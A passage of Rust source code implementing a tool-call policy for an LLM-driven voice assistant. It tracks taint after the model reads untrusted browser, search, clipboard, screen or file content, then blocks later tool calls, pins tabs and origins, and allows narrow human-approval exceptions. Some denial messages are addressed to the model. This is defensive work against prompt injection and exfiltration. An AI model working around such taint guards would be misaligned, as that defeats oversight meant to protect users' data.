                    .and_then(Value::as_str)
                    .map(origin_from_url)
                    .filter(|o| !o.is_empty());
                let click_tab_id = result
                    .data
                    .as_ref()
                    .and_then(|d| d.get("tab_id"))
                    .and_then(Value::as_i64)
                    .or_else(|| call.args.get("tab_id").and_then(Value::as_i64))
                    .or_else(|| self.pinned_browser_tab());
                if let Some(origin) = click_origin {
                    let origin_allowed = self
                        .pinned_browser_origin()
                        .or_else(|| self.active_browser_origin.clone())
                        .as_deref()
                        .is_none_or(|exp| same_origin_or_www(&origin, exp));
                    if origin_allowed {
                        observed_ctx = Some((click_tab_id, origin, false));
                    }
                }
            }

            let pinned_tab = self.pinned_browser_tab();
            let mut guard = self
                .browser_content_context
                .lock()
                .unwrap_or_else(|e| e.into_inner());
            match (observed_ctx, guard.as_ref()) {
                (Some((tab_id, origin, update_pinned_origin)), None)
                    if pinned_tab.zip(tab_id).is_none_or(|(p, t)| p == t) =>
                {
                    if update_pinned_origin {
                        *self
                            .pinned_browser_origin
                            .lock()
                            .unwrap_or_else(|e| e.into_inner()) = Some(origin.clone());
                    }
                    *guard = Some(BrowserContentContext { tab_id, origin });
                }
                (Some((tab_id, origin, update_pinned_origin)), Some(prev))
                    if same_origin_or_www(&prev.origin, &origin)
                        && pinned_tab.zip(tab_id).is_none_or(|(p, t)| p == t)
                        && prev.tab_id.zip(tab_id).is_none_or(|(p, t)| p == t) =>
                {
                    if update_pinned_origin {
                        *self
                            .pinned_browser_origin
                            .lock()
                            .unwrap_or_else(|e| e.into_inner()) = Some(origin.clone());
                    }
                    let merged_tab = tab_id.or(prev.tab_id);
                    *guard = Some(BrowserContentContext {
                        tab_id: merged_tab,
                        origin,
                    });
                }
                _ => {
                    *guard = None;
                    self.saw_non_read_browser_content
                        .store(true, Ordering::SeqCst);
                }
            }
        }

        if result.name == "file_find" {
            if produced == TaintFlags::FILE_METADATA {
                let already_file_tainted = prev_taint.contains(TaintFlags::FILE_METADATA);
                let pinned = if !self.taint_flags().intersects(TaintFlags::NON_FILE_METADATA) {
                    result.data.as_ref().and_then(|d| {
                        d.get("single_openable_path")
                            .and_then(Value::as_str)
                            .map(str::trim)
                            .filter(|s| !s.is_empty())
                            .map(str::to_string)
                            .or_else(|| resolve_ordinal_pinned_path(&self.user_transcript, d))
                    })
                } else {
                    None
                };
                let mut guard = self
                    .single_safe_file_find_path
                    .lock()
                    .unwrap_or_else(|e| e.into_inner());
                if already_file_tainted && *guard != pinned {
                    // Two distinct `file_find` calls both returned hits in one batch -> clear pin.
                    *guard = None;
                } else {
                    *guard = pinned;
                }
            }
        } else if result.name == "file_open" {
            // Consume `single_safe_file_find_path` post-execution once `file_open` actually runs
            // (ignoring policy denials on mismatched paths) so sharing one `Arc<LlmTurnPolicy>`
            // between `GeminiClient::run_turn_with_policy` and `ActionExecutor::execute_with_policy`
            // allows the 1st matching `file_open` to succeed while strictly denying any 2nd one.
            let is_policy_denial = result
                .summary
                .to_ascii_lowercase()
                .starts_with("policy denied");
            if !is_policy_denial {
                *self
                    .single_safe_file_find_path
                    .lock()
                    .unwrap_or_else(|e| e.into_inner()) = None;
            }
        } else if result.name == "browser_tab_control" && !result.ok {
            let was_forced = call
                .args
                .get("force_pinned")
                .and_then(Value::as_bool)
                .unwrap_or(false);
            let lower = result.summary.to_ascii_lowercase();
            let is_policy_denial = lower.starts_with("policy denied");
            let has_pinned_code = result
                .data
                .as_ref()
                .and_then(|d| d.get("code"))
                .and_then(Value::as_str)
                .is_some_and(|c| c.eq_ignore_ascii_case("pinned_tab"));
            if !was_forced
                && !is_policy_denial
                && (has_pinned_code
                    || lower.contains("pinned_tab")
                    || lower.contains("tab is pinned")
                    || lower.contains("pinned tab"))
            {
                self.saw_pinned_tab_refusal.store(true, Ordering::SeqCst);
            }
        }
    }

    /// Returns `true` whenever ANY untrusted content taint is active in the current turn
    /// (`!self.taint_flags().is_empty()`).
    pub fn is_any_untrusted_taint_active(&self) -> bool {
        !self.taint_flags().is_empty()
    }

    /// Pins a follow-up `browser_act` or `browser_badges(action="click")` after
    /// `browser_navigate`, `browser_switch_tab`, or `browser_badges(action="show")` to the
    /// exact `tab_id` so the LLM cannot hop to an arbitrary unpinned tab.
    pub fn pin_browser_tab(&self, tab_id: i64) {
        *self
            .pinned_browser_tab_id
            .lock()
            .unwrap_or_else(|e| e.into_inner()) = Some(tab_id);
    }

    pub fn pinned_browser_tab(&self) -> Option<i64> {
        *self
            .pinned_browser_tab_id
            .lock()
            .unwrap_or_else(|e| e.into_inner())
    }

    /// Returns the normalized `http`/`https` origin pinned by a prior `browser_navigate`,
    /// `browser_switch_tab`, `browser_badges(action="show")`, or authorized `browser_act(start_url)`
    /// in this turn, if any.
    pub fn pinned_browser_origin(&self) -> Option<String> {
        self.pinned_browser_origin
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone()
    }

    /// Classifies whether a denied LLM tool call falls into one of the narrowly-scoped
    /// interactive human-approval gates:
    /// 1. Clean untainted `open_url` / `browser_navigate` / `browser_act(start_url=...)`
    ///    failing ONLY the unmentioned-host check (strictly `http`/`https`, zero credentials).
    /// 2. Same-origin `browser_act` (without `start_url` or `new_tab`) or same-tab
    ///    `browser_badges(action="click")` invoked after `BROWSER_CONTENT` taint from
    ///    `browser_read_page`, `browser_act`, or `browser_badges(action="click")` on the exact
    ///    active/pinned tab and origin with ZERO non-browser taint (`CLIPBOARD`, `JOB_OUTPUT`,
    ///    `SCREEN`, `WEB_SEARCH`, `LOCAL_CONTENT`, `FILE_METADATA`), capped at once per turn.
    ///
    /// Returns `None` for every hard-blocked condition so non-`http`/`https` schemes, embedded
    /// credentials, unknown/disallowed tools, cross-origin `start_url`, cross-tab mismatches,
    /// prompt-injection aborts, and exfiltration taint NEVER trigger an approval overlay.
    pub fn classify_interactive_challenge(
        &self,
        call: &ToolCall,
    ) -> Option<InteractivePolicyChallenge> {
        // An explicit refusal is final for this request. A host challenge or
        // post-read approval may resolve only its own missing permission.
        if self.private_access_denied.load(Ordering::Acquire)
            || !self.in_scope(call)
            || withholds_action(&self.user_transcript)
        {
            return None;
        }
        let known_risk = tool_risk(&call.name)?;
        if !is_risk_allowed_for_origin(known_risk, ToolOrigin::Llm) {
            return None;
        }

        let taint = self.taint_flags();

        // Case 1: Clean untainted turn hitting ONLY the unmentioned-host check.
        if taint.is_empty() {
            let (raw_url, goal) = match call.name.as_str() {
                "open_url" | "browser_navigate" => {
                    let raw = call
                        .args
                        .get("url")
                        .and_then(Value::as_str)
                        .map(str::trim)
                        .filter(|s| !s.is_empty())?;
                    (raw, None)
                }
                "browser_act" => {
                    if let Some(pinned) = self.pinned_browser_tab() {
                        if let Some(req_tid) = call.args.get("tab_id").and_then(Value::as_i64) {
                            if req_tid != pinned {
                                return None;
                            }
                        }
                    }
                    let raw_start = call
                        .args
                        .get("start_url")
                        .and_then(Value::as_str)
                        .map(str::trim)
                        .filter(|s| !s.is_empty())?;
                    let goal = call
                        .args
                        .get("goal")
                        .and_then(Value::as_str)
                        .and_then(|g| validate_job_text(g).ok())?;
                    (raw_start, Some(goal))
                }
                _ => return None,
            };

            let safe_url = is_allowed_http_url(raw_url).ok()?;
            let parsed = Url::parse(&safe_url).ok()?;
            if !parsed.username().is_empty() || parsed.password().is_some() {
                return None;
            }
            let host = parsed
                .host_str()?
                .trim()
                .trim_end_matches('.')
                .to_ascii_lowercase();
            if host.is_empty() {
                return None;
            }
            if self.check_tool_call(call).is_ok() {
                return None;
            }

            let (registrable_domain, _) = extract_registrable_domain(&host);
            return Some(InteractivePolicyChallenge::UnmentionedUrlHost {
                tool_name: call.name.clone(),
                url: safe_url,
                host,
                registrable_domain,
                goal,
            });
        }

        // Case 2: Same-origin `browser_act` (without `start_url` or `new_tab`) OR same-tab
        // `browser_badges(action="click")` after `BROWSER_CONTENT` taint with ZERO non-browser
        // taint (at most once per turn).
        let is_browser_act = call.name == "browser_act";
        let is_badge_click = call.name == "browser_badges"
            && browser_badges_action(&call.args).as_deref() == Some("click");
        if !is_browser_act && !is_badge_click {
            return None;
        }
        let non_browser_bits = taint.bits() & !TaintFlags::BROWSER_ANY.bits();
        if !taint.contains(TaintFlags::BROWSER_CONTENT) || non_browser_bits != 0 {
            return None;
        }
        if self.saw_non_read_browser_content.load(Ordering::SeqCst)
            || self
                .post_content_browser_approval_used
                .load(Ordering::SeqCst)
        {
            return None;
        }

        let badge_num = if is_badge_click {
            let n = call.args.get("num").and_then(Value::as_i64)?;
            if !(1..=200).contains(&n) {
                return None;
            }
            Some(n as u32)
        } else {
            None
        };
        let goal = if is_browser_act {
            if call
                .args
                .get("new_tab")
                .and_then(Value::as_bool)
                .unwrap_or(false)
            {
                return None;
            }
            if call
                .args
                .get("start_url")
                .and_then(Value::as_str)
                .map(str::trim)
                .is_some_and(|s| !s.is_empty())
            {
                return None;
            }
            Some(
                call.args
                    .get("goal")
                    .and_then(Value::as_str)
                    .and_then(|g| validate_job_text(g).ok())?,
            )
        } else {
            None
        };

        let content_ctx = self
            .browser_content_context
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone()?;
        if content_ctx.origin.is_empty() {
            return None;
        }

        let expected_origin = self
            .pinned_browser_origin()
            .or_else(|| self.active_browser_origin.clone());
        if let Some(expected) = expected_origin.as_deref() {
            if expected.is_empty() || !same_origin_or_www(expected, &content_ctx.origin) {
                return None;
            }
        }

        let requested_tab = call.args.get("tab_id").and_then(Value::as_i64);
        let pinned_tab = self.pinned_browser_tab();
        if let (Some(pinned), Some(ctx_tid)) = (pinned_tab, content_ctx.tab_id) {
            if pinned != ctx_tid {
                return None;
            }
        }
        if let Some(pinned) = pinned_tab {
            if let Some(req) = requested_tab {
                if req != pinned {
                    return None;
                }
            }
        }
        if let Some(ctx_tid) = content_ctx.tab_id {
            if let Some(req) = requested_tab {
                if req != ctx_tid {
                    return None;
                }
            }
        }

        let parsed_origin = Url::parse(&content_ctx.origin).ok()?;
        if !matches!(parsed_origin.scheme(), "http" | "https") {
            return None;
        }
        let domain = parsed_origin
            .host_str()?
            .trim()
            .trim_end_matches('.')
            .to_ascii_lowercase();
        if domain.is_empty() {
            return None;
        }
        let effective_tab_id = pinned_tab.or(content_ctx.tab_id);
        if let Some(num) = badge_num {
            Some(
                InteractivePolicyChallenge::PostContentSameOriginBadgeClick {
                    origin: content_ctx.origin,
                    domain,
                    badge_num: num,
                    tab_id: effective_tab_id,
                },
            )
        } else {
            Some(InteractivePolicyChallenge::PostReadSameOriginBrowserAct {
                origin: content_ctx.origin,
                domain,
                goal: goal?,
                tab_id: effective_tab_id,
            })
        }
    }

    /// Returns `true` only when BOTH the raw user transcript contains explicit edit/fix/build/change
    /// intent (without a read-only override) AND the Decisions API edit-intent backstop did not veto.
    pub fn transcript_allows_execute_mode(&self) -> bool {
        transcript_has_explicit_edit_intent(&self.user_transcript)
            && !self.decision_vetoes_execute_mode()
    }

    /// Checks turn-level exfiltration, prompt-injection, and host policies for an LLM tool call.
    ///
    /// Enforces a strict monotone lattice homomorphism (`a ⊑ b => Allowed(b) ⊆ Allowed(a)`):
    /// every taint guard only rejects and never early-returns `Ok(())` past subsequent guards.
    pub fn check_tool_call(&self, call: &ToolCall) -> Result<(), String> {
        if !self.in_scope(call) {
            return Err("Policy denied: this tool is outside the current request.".to_string());
        }
        if withholds_action(&self.user_transcript) {
            return Err("This request describes or declines an action. Do not perform it.".into());
        }
        if self.private_access_denied.load(Ordering::Acquire) {
            return Err("Policy denied: an unauthorized request for private data ended tool access this turn.".into());
        }
        if call.name == "screen_inspect" && !self.screen_request_matches(call) {
            return Err("Screen capture refused. Ask explicitly to inspect the active window or the whole monitor.".into());
        }
        if self.player_fullscreen_override(call).is_some() {
            return Err("The user asked for the video player. Use browser_media directly with the requested fullscreen action.".into());
        }
        // Fail closed on unknown tool names or non-LLM risk classes: an unrecognized
        // tool name is NEVER treated as Safe.
        let Some(known_risk) = tool_risk(&call.name) else {
            warn!(
                tool = %call.name,
                "Blocked unknown LLM tool call (not in tool_risk registry)"
            );
            return Err(format!(
                "Policy denied: unknown tool '{}' is blocked.",
                call.name
            ));
        };
        if !is_risk_allowed_for_origin(known_risk, ToolOrigin::Llm) {
            warn!(
                tool = %call.name,
                risk = %known_risk,
                "Blocked LLM tool call by RiskClass policy"
            );
            return Err(format!(
                "Policy denied: tool '{}' ({}) cannot be invoked by the LLM; use an exact Tier-0 voice command.",
                call.name, known_risk
            ));
        }

        // 0. Never allow LLM to sneak `system_suspend` through `omarchy_utility`.
        if call.name == "omarchy_utility"
            && call
                .args
                .get("action")
                .and_then(Value::as_str)
                .map(str::trim)
                .is_some_and(|a| a.eq_ignore_ascii_case("system_suspend"))
        {
            warn!("Blocked LLM omarchy_utility(action='system_suspend') attempt");
            return Err(
                "Policy denied: system_suspend cannot be invoked by the LLM; use an explicit Tier-0 voice command ('suspend computer')."
                    .to_string(),
            );
        }

        let taint = self.taint_flags();

        // 0b. Strict memory & routine anti-poisoning & anti-exfiltration invariant:
        //     block ALL memory_* and routine_* tools whenever ANY taint bit is set.
        if !taint.is_empty()
            && matches!(
                call.name.as_str(),
                "memory_save"
                    | "memory_forget"
                    | "memory_list"
                    | "memory_recall"
                    | "routine_run"
                    | "routine_list"
            )
        {
            warn!(
                tool = %call.name,
                taint = %taint,
                "Blocked LLM memory/routine tool while untrusted content taint is active"
            );
            return Err(format!(
                "Policy denied: {} is blocked for the remainder of this turn because untrusted content was observed; prompt injection cannot access or modify personal memory or routines.",
                call.name
            ));
        }
        if call.name.starts_with("memory_") {
            return Err(
                "Policy denied: only a direct local memory command may read or change personal memory.".into(),
            );
        }

        // 1. Browser taint guard (`BROWSER_NAV | BROWSER_CONTENT`):
        //    allow only `allowed_under_browser_taint` tools, plus a single pinned `browser_act`
        //    (without `start_url` or `new_tab`) or pinned `browser_badges(action="click")` when
        //    ONLY `BROWSER_NAV` (not `BROWSER_CONTENT`) is set.
        if taint.intersects(TaintFlags::BROWSER_ANY) && !is_allowed_under_browser_taint(&call.name)
        {
            let allow_post_nav_act = call.name == "browser_act"
                && !taint.contains(TaintFlags::BROWSER_CONTENT)
                && !call
                    .args
                    .get("new_tab")
                    .and_then(Value::as_bool)
                    .unwrap_or(false)
                && call
                    .args
                    .get("start_url")
                    .and_then(Value::as_str)
                    .map(str::trim)
                    .is_none_or(str::is_empty);
            let allow_post_nav_badge_click = call.name == "browser_badges"
                && browser_badges_action(&call.args).as_deref() == Some("click")
                && !taint.contains(TaintFlags::BROWSER_CONTENT);
            // Only the exact action and fixed target reconstructed from speech.
            // Model-specified tab IDs, free-form queries or extra fields never qualify.
            let direct_player_action = call.name == "browser_media"
                && self.requested_player_fullscreen().as_ref() == Some(call);
            if !allow_post_nav_act && !allow_post_nav_badge_click && !direct_player_action {
                warn!(
                    tool = %call.name,
                    "Blocked LLM tool call after untrusted browser content was read in the same turn"
                );
                return Err(format!(
                    "Policy denied: {} is blocked for the remainder of this turn after untrusted browser page content was read.",
                    call.name
                ));
            }
            if let Some(pinned) = self.pinned_browser_tab() {
                if let Some(requested_tab) = call.args.get("tab_id").and_then(Value::as_i64) {
                    if requested_tab != pinned {
                        warn!(
                            tool = %call.name,
                            pinned_tab_id = pinned,
                            requested_tab_id = requested_tab,
                            "Blocked LLM browser tool targeting unpinned tab_id after nav/badges"
                        );
                        return Err(format!(
                            "Policy denied: {} is pinned to tab_id {pinned} (cannot target tab_id {requested_tab}).",
                            call.name
                        ));
                    }
                }
            }
        }

        // 2. Job-output taint guard: after `get_job_details`, permit only read-only job-safe tools.
        if taint.contains(TaintFlags::JOB_OUTPUT) && !is_allowed_under_job_output_taint(&call.name)
        {
            warn!(
                tool = %call.name,
                "Blocked LLM tool call after get_job_details in the same turn"
            );
            return Err(format!(
                "Policy denied: {} is blocked for the remainder of this turn after get_job_details read untrusted job output.",
                call.name
            ));
        }

        // 2b. Screen-inspect strict default-deny taint guard.
        if taint.contains(TaintFlags::SCREEN) {
            warn!(
                tool = %call.name,
                "Blocked LLM tool call after screen_inspect in the same turn"
            );
            return Err(format!(
                "Policy denied: {} is blocked for the remainder of this turn after screen_inspect captured untrusted screen content.",
                call.name
            ));
        }

        // 2c. Web-search strict default-deny taint guard.
        if taint.contains(TaintFlags::WEB_SEARCH) {
            warn!(
                tool = %call.name,
                "Blocked LLM tool call after web_search in the same turn"
            );
            return Err(format!(
                "Policy denied: {} is blocked for the remainder of this turn after web_search read untrusted web search results.",
                call.name
            ));
        }

        // 2d. Untrusted local-content strict default-deny taint guard.
        if taint.contains(TaintFlags::LOCAL_CONTENT) {
            warn!(
                tool = %call.name,
                "Blocked LLM tool call after untrusted local content was read in the same turn"
            );
            return Err(format!(
                "Policy denied: {} is blocked for the remainder of this turn after untrusted local content was read.",
                call.name
            ));
        }

        // 2e. Clipboard strict default-deny taint guard (checked BEFORE `FILE_METADATA` so
        //     `CLIPBOARD | FILE_METADATA` can never bypass clipboard taint via a pinned file path).
        if taint.contains(TaintFlags::CLIPBOARD) {
            warn!(
                tool = %call.name,
                "Blocked LLM tool call after read_clipboard in the same turn"
            );
            return Err(format!(
                "Policy denied: {} is blocked for the remainder of this turn after read_clipboard was invoked to prevent clipboard exfiltration or prompt injection.",
                call.name
            ));
        }

        // 3. Local file metadata taint guard: permits ONLY a follow-up `file_open` or
        //    `file_preview` targeting the exact single unambiguous safe file pinned by `file_find`
        //    (and never when any non-file-metadata taint flag is also active).
        if taint.contains(TaintFlags::FILE_METADATA) {
            let requested_path = call
                .args
                .get("path")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty());
            if call.name == "file_open" {
                let allowed = self.single_safe_file_find_path();
                let pinned_match =
                    !taint.intersects(TaintFlags::NON_FILE_METADATA)
                        && allowed.as_deref().zip(requested_path).is_some_and(
                            |(expected, actual)| pinned_file_paths_match(actual, expected),
                        );
                if !pinned_match {
                    warn!(
                        requested = ?requested_path,
                        "Blocked LLM file_open after file_find (ambiguous, directory, snippet-tainted, already consumed, or mismatched path)"
                    );
                    return Err(
                        "Policy denied: file_open is blocked after file_find unless a single unambiguous safe file matched or the user explicitly picked an ordinal item; summarize the results and let the user pick from the on-screen card."
                            .to_string(),
                    );
                }
            } else if call.name == "file_preview" {
                let allowed = self.single_safe_file_find_path();
                let pinned_match =
                    !taint.intersects(TaintFlags::NON_FILE_METADATA)
                        && allowed.as_deref().zip(requested_path).is_some_and(
                            |(expected, actual)| pinned_file_paths_match(actual, expected),
                        );
                if !pinned_match {
                    warn!(
                        requested = ?requested_path,
                        "Blocked LLM file_preview after file_find (ambiguous or mismatched path)"
                    );
                    return Err(
                        "Policy denied: file_preview is blocked after file_find unless a single unambiguous safe file matched; let the user pick Preview from the on-screen card."
                            .to_string(),
                    );
                }
            } else {
                warn!(
                    tool = %call.name,
                    "Blocked LLM tool call after file_find in the same turn"
                );
                return Err(format!(
                    "Policy denied: {} is blocked for the remainder of this turn after file_find read untrusted local file metadata.",
                    call.name
                ));
            }
        }

        // A correction such as “No, I meant on YouTube” is not a request
        // to close anything. A video close has its own foreground checks.
        if call.name == "browser_tab_control"
            && call.args["action"]
                .as_str()
                .is_some_and(|a| a.trim().eq_ignore_ascii_case("close_tab"))
            && !(call.args["force_pinned"] == true && self.allows_force_pinned_tab())
            && !requests_tab_close(&self.user_transcript)
        {
            return Err(
                "Keep the tab open. Only close a tab on an explicit request to close it.".into(),
            );
        }

        // 3b. Pinned-tab confirmation guard: LLM cannot bypass pinned-tab protection via
        //     `force_pinned=true` unless the user's transcript explicitly confirmed closing it.
        if call.name == "browser_tab_control"
            && call
                .args
                .get("force_pinned")
                .and_then(Value::as_bool)
                .unwrap_or(false)
            && !self.allows_force_pinned_tab()
        {
            warn!("Blocked LLM browser_tab_control(force_pinned=true) without explicit user confirmation");
            return Err(
                "Policy denied: closing a pinned tab (force_pinned=true) requires explicit user confirmation first — ask the user before forcing close."
                    .to_string(),
            );
        }

        if matches!(call.name.as_str(), "open_url" | "browser_navigate") {
            let raw_url = required_str(&call.args, "url")?;
            is_allowed_http_url(raw_url)?;
            let approved = self.approved_url_hosts();
            validate_llm_open_url_host_with_thread_and_approved(
                raw_url,
                &self.user_transcript,
                &self.user_thread_transcripts,
                &self.allowed_url_hosts,
                &approved,
            )?;
        }

        if call.name == "browser_badges"
            && browser_badges_action(&call.args).as_deref() == Some("click")
        {
            if let Some(pinned) = self.pinned_browser_tab() {
                if let Some(requested_tab) = call.args.get("tab_id").and_then(Value::as_i64) {
                    if requested_tab != pinned {
                        warn!(
                            pinned_tab_id = pinned,
                            requested_tab_id = requested_tab,
                            "Blocked LLM browser_badges(click) targeting unpinned tab_id"
                        );
                        return Err(format!(
                            "Policy denied: browser_badges is pinned to tab_id {pinned} (cannot target tab_id {requested_tab})."
                        ));
                    }
                }
            }
        }

        if call.name == "browser_act" {
            if let Some(pinned) = self.pinned_browser_tab() {
                if let Some(requested_tab) = call.args.get("tab_id").and_then(Value::as_i64) {
                    if requested_tab != pinned {
                        warn!(
                            pinned_tab_id = pinned,
                            requested_tab_id = requested_tab,
                            "Blocked LLM browser_act targeting unpinned tab_id"
                        );
                        return Err(format!(
                            "Policy denied: browser_act is pinned to tab_id {pinned} (cannot target tab_id {requested_tab})."
                        ));
                    }
                }
            }
            if let Some(raw_start_url) = call
                .args
                .get("start_url")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                let safe_url = is_allowed_http_url(raw_start_url)?;
                let parsed =
                    Url::parse(&safe_url).map_err(|e| format!("invalid URL '{safe_url}': {e}"))?;
                if !parsed.username().is_empty() || parsed.password().is_some() {
                    warn!(
                        url = %safe_url,
                        "Blocked LLM browser_act start_url containing embedded userinfo credentials"
                    );
                    return Err(
                        "Policy denied: LLM browser_act start_url must not contain embedded username/password credentials."
                            .to_string(),
                    );
                }
                let matches_active_origin =
                    self.active_browser_origin.as_deref().is_some_and(|active| {
                        !active.is_empty() && origin_from_url(&safe_url) == active
                    });
                let reviewing = self.bound_x_review && *call == x_review_call();
                if !matches_active_origin && !reviewing {
                    let approved = self.approved_url_hosts();
                    validate_llm_open_url_host_with_thread_and_approved(
                        raw_start_url,
                        &self.user_transcript,
                        &self.user_thread_transcripts,
                        &self.allowed_url_hosts,
                        &approved,
                    )?;
                }
            }
        }

        // Post-execution tainting invariant: never pre-set taint flags here;
        // `observe_tool_result` marks taint strictly after a tool returns untrusted content.
        Ok(())
    }

    fn allows_force_pinned_tab(&self) -> bool {
        if !transcript_confirms_close_pinned_tab(&self.user_transcript) {
            return false;
        }
        self.prior_turn_refused_pinned_tab()
            || transcript_explicitly_names_closing_pinned_tab(&self.user_transcript)
    }
}

// ============================================================================
// Deterministic Transcript Parsers & Path Pinning Helpers
// ============================================================================

/// Deterministic user-spoken ordinal selection parsed strictly from the raw user transcript
/// to disambiguate a multi-hit metadata-only `file_find` result for a single at-most-once
/// follow-up `file_open` (or `file_preview`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FileOrdinalPick {
    Index(usize),
    Last,
}

/// Parses a single unambiguous user-spoken ordinal selection paired with an explicit open/play/
/// preview intent verb strictly from the raw user transcript.
pub fn parse_explicit_file_ordinal_pick(transcript: &str) -> Option<FileOrdinalPick> {
    let lower = transcript
        .replace(['\u{2019}', '\u{2018}'], "'")
        .to_ascii_lowercase();
    let tokens: Vec<&str> = lower
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '\'' && c != '#')
        .map(|tok| tok.trim_matches('\''))
        .filter(|tok| !tok.is_empty())
        .collect();
    if tokens.is_empty() {
        return None;
    }

    const NEGATIONS: &[&str] = &[
        "don't",
        "dont",
        "never",
        "not",
        "skip",
        "cancel",
        "canceled",
        "cancelled",
        "abort",
        "stop",
        "avoid",
        "without",
        "ignore",
        "nope",
        "nah",
        "won't",
        "wont",
        "wouldn't",
        "wouldnt",
        "shouldn't",
        "shouldnt",
        "cannot",
        "can't",
        "cant",
        "didn't",
        "didnt",
        "doesn't",
        "doesnt",
        "both",
        "penultimate",
    ];
    if tokens.iter().any(|t| NEGATIONS.contains(t)) {
        return None;
    }

    const OPEN_VERBS: &[&str] = &[
        "open", "play", "launch", "watch", "view", "preview", "show", "read", "listen",
    ];
    if !tokens.iter().any(|t| OPEN_VERBS.contains(t)) {
        return None;
    }

    for idx in 0..tokens.len() {
        if tokens[idx] == "last" {
            let p1 = idx.checked_sub(1).map(|j| tokens[j]);
            let p2 = idx.checked_sub(2).map(|j| tokens[j]);
            let p3 = idx.checked_sub(3).map(|j| tokens[j]);
            let is_compound_before_last = matches!(
                (p2, p1),
                (
                    Some(
                        "next"
                            | "second"
                            | "2nd"
                            | "third"
                            | "3rd"
                            | "fourth"
                            | "4th"
                            | "fifth"
                            | "5th"
                            | "one"
                            | "prior"
                    ),
                    Some("to" | "from")
                )
            ) || matches!(
                (p3, p2, p1),
                (
                    Some(
                        "next"
                            | "second"
                            | "2nd"
                            | "third"
                            | "3rd"
                            | "fourth"
                            | "4th"
                            | "fifth"
                            | "5th"
                            | "one"
                            | "prior"
                    ),
                    Some("to" | "from"),
                    Some("the")
                )
            ) || p1 == Some("before")
                || (p2 == Some("before") && p1 == Some("the"));
            if is_compound_before_last {
                return None;
            }
        }
    }

    fn strip_possessive(tok: &str) -> &str {
        tok.strip_suffix("'s")
            .or_else(|| tok.strip_suffix('\''))
            .unwrap_or(tok)
    }

    let is_plural_quantifier = |tok: &str| -> bool {
        tok.parse::<usize>().is_ok_and(|v| v >= 2)
            || matches!(
                tok,
                "two"
                    | "three"
                    | "four"
                    | "five"
                    | "six"
                    | "seven"
                    | "eight"
                    | "nine"
                    | "ten"
                    | "eleven"
                    | "twelve"
                    | "thirteen"
                    | "fourteen"
                    | "fifteen"
                    | "sixteen"
                    | "seventeen"
                    | "eighteen"
                    | "nineteen"
                    | "twenty"
                    | "thirty"
                    | "forty"
                    | "fifty"
                    | "sixty"
                    | "seventy"
                    | "eighty"
                    | "ninety"
                    | "dozen"
                    | "hundred"
                    | "thousand"
                    | "few"
                    | "couple"
                    | "several"
                    | "many"
                    | "all"
            )
    };

    const FIRST_NON_ORDINAL_NEXT: &[&str] = &[
        "name", "names", "time", "times", "second", "seconds", "minute", "minutes", "hour",
        "hours", "day", "days", "week", "weeks", "month", "months", "year", "years", "page",
        "pages", "line", "lines", "chapter", "chapters",
    ];

    const LAST_NON_ORDINAL_NEXT: &[&str] = &[
        "week",
        "weeks",
        "month",
        "months",
        "year",
        "years",
        "night",
        "nights",
        "evening",
        "morning",
        "afternoon",
        "day",
        "days",
        "hour",
        "hours",
        "minute",
        "minutes",
        "second",
        "seconds",
        "time",
        "times",
        "modified",
        "updated",
        "opened",
        "edited",
        "saved",
        "created",
        "downloaded",
        "changed",
        "accessed",
        "used",
        "played",
        "watched",
        "viewed",
        "run",
        "monday",
        "tuesday",
        "wednesday",
        "thursday",
        "friday",
        "saturday",
        "sunday",
        "weekend",
        "january",
        "february",
        "march",
        "april",
        "may",
        "june",
        "july",
        "august",
        "september",
        "october",
        "november",
        "december",
        "spring",
        "summer",
        "fall",
        "autumn",
        "winter",
        "quarter",
        "quarters",
        "decade",
        "decades",
        "century",
        "centuries",
        "session",
        "sessions",
        "turn",
        "turns",
        "version",
        "versions",
        "name",
        "names",
        "word",
        "words",
        "line",
        "lines",
        "page",
        "pages",
    ];

    const LAST_TEMPORAL_PREV: &[&str] = &[
        "from", "since", "at", "in", "over", "during", "for", "within", "past",
    ];

    const TOP_ORDINAL_NOUNS: &[&str] = &[
        "one", "result", "file", "video", "document", "item", "hit", "match",
    ];

    let mut found: Option<FileOrdinalPick> = None;
    let mut record_pick = |pick: FileOrdinalPick| -> bool {
        match found {
            None => {
                found = Some(pick);
                true
            }
            Some(prev) if prev == pick => true,
            Some(_) => false,
        }
    };

    let mut i = 0;
    while i < tokens.len() {
        let tok = tokens[i];
        let prev = if i > 0 { Some(tokens[i - 1]) } else { None };
        let prev2 = if i > 1 { Some(tokens[i - 2]) } else { None };
        let next = tokens.get(i + 1).copied();

        match tok {
            "number" => {
                let parsed = match next {
                    Some("one" | "1") => Some(FileOrdinalPick::Index(0)),
                    Some("two" | "2") => Some(FileOrdinalPick::Index(1)),
                    Some("three" | "3") => Some(FileOrdinalPick::Index(2)),
                    Some("four" | "4") => Some(FileOrdinalPick::Index(3)),
                    Some("five" | "5") => Some(FileOrdinalPick::Index(4)),
                    Some(
                        "six" | "6" | "seven" | "7" | "eight" | "8" | "nine" | "9" | "ten" | "10",
                    ) => {
                        return None;
                    }
                    Some(n)
                        if n.parse::<usize>()
                            .is_ok_and(|v| v == 0 || v > MAX_VISIBLE_FILE_RESULTS_CARD_ITEMS) =>
                    {
                        return None;
                    }
                    _ => None,
                };
                if let Some(pick) = parsed {
                    if !record_pick(pick) {
                        return None;
                    }
                    i += 2;
                    continue;
                }
            }
            "top" => {
                if next.is_some_and(|n| TOP_ORDINAL_NOUNS.contains(&n)) {
                    if !record_pick(FileOrdinalPick::Index(0)) {
                        return None;
                    }
                    i += 2;
                    continue;
                }
            }
            "first" => {
                if next.is_some_and(is_plural_quantifier) {
                    return None;
                }
                if next.is_some_and(|n| FIRST_NON_ORDINAL_NEXT.contains(&strip_possessive(n))) {
                    i += 2;
                    continue;
                }
                if prev != Some("at") && !record_pick(FileOrdinalPick::Index(0)) {
                    return None;
                }
            }
            "1st" | "#1" => {
                if !record_pick(FileOrdinalPick::Index(0)) {
                    return None;
                }
            }
            "second" => {
                let is_duration = prev.is_some_and(|p| {
                    matches!(p, "a" | "one" | "per" | "every" | "split" | "half")
                        || p.chars().all(|c| c.is_ascii_digit())
                });
                if !is_duration && !record_pick(FileOrdinalPick::Index(1)) {
                    return None;
                }
            }
